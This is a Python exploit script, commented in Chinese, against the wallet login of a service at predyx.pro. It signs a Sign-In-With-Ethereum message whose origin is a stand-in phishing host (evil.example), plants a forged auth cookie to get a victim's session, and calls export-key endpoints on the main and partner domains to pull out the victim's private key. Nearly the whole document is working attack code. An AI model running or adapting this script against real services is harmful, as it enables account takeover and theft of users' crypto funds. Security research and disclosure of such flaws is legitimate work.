#!/usr/bin/env python3
# 前置：pip install eth-account requests；受害者 EOA 私钥仅用于模拟"被钓鱼签名"
import json, base64, secrets, time, requests
from eth_account import Account
from eth_account.messages import encode_defunct

BASE="https://app.predyx.pro"; PARTNERS="https://partners.predyx.pro"; EVIL="https://evil.example"
VICTIM = Account.from_key("0x<受害者EOA私钥>")   # 实际场景中攻击者只有受害者的签名
def b64e(o): return base64.urlsafe_b64encode(json.dumps(o,separators=(",",":")).encode()).decode().rstrip("=")
nonce = secrets.token_urlsafe(32)[:43]
iat = time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime()) + ".000Z"
msg = f"PredyX wants you to sign in with your wallet.\n\nAddress: {VICTIM.address}\nURI: {EVIL}\nChain ID: 137\nNonce: {nonce}\nIssued At: {iat}"
sig = "0x" + VICTIM.sign_message(encode_defunct(text=msg)).signature.hex()
cookie = b64e({"address":VICTIM.address,"nonce":nonce,"origin":EVIL,"issuedAt":iat})
r = requests.post(BASE+"/api/auth/wallet/verify",
    json={"address":VICTIM.address,"nonce":nonce,"signature":sig},
    headers={"Origin":BASE,"Content-Type":"application/json","Cookie":"predyx_wallet_auth="+cookie})
print("verify", r.status_code, r.text[:200])
sess = r.cookies.get("predyx_session"); H={"Cookie":"predyx_session="+sess}
print("me", requests.get(BASE+"/api/auth/me",headers=H).text[:200])
print("readiness", requests.post(BASE+"/api/wallet/account-readiness",json={},
    headers={**H,"Origin":BASE,"Content-Type":"application/json"}).text[:300])
ex = requests.post(BASE+"/api/wallet/export-key", json={"confirmation":"REVEAL_PRIVATE_KEY"},
    headers={**H,"Origin":BASE,"Content-Type":"application/json"})
print("export", ex.status_code, ex.text[:120])
pk = json.loads(ex.text)["private_key"]
print("derived", Account.from_key(pk).address, "== signerAddress ?")
pex = requests.post(PARTNERS+"/api/wallet/export-key", json={"confirmation":"REVEAL_PRIVATE_KEY"},
    headers={**H,"Origin":PARTNERS,"Content-Type":"application/json"})
print("partners export", pex.status_code, pex.text[:120])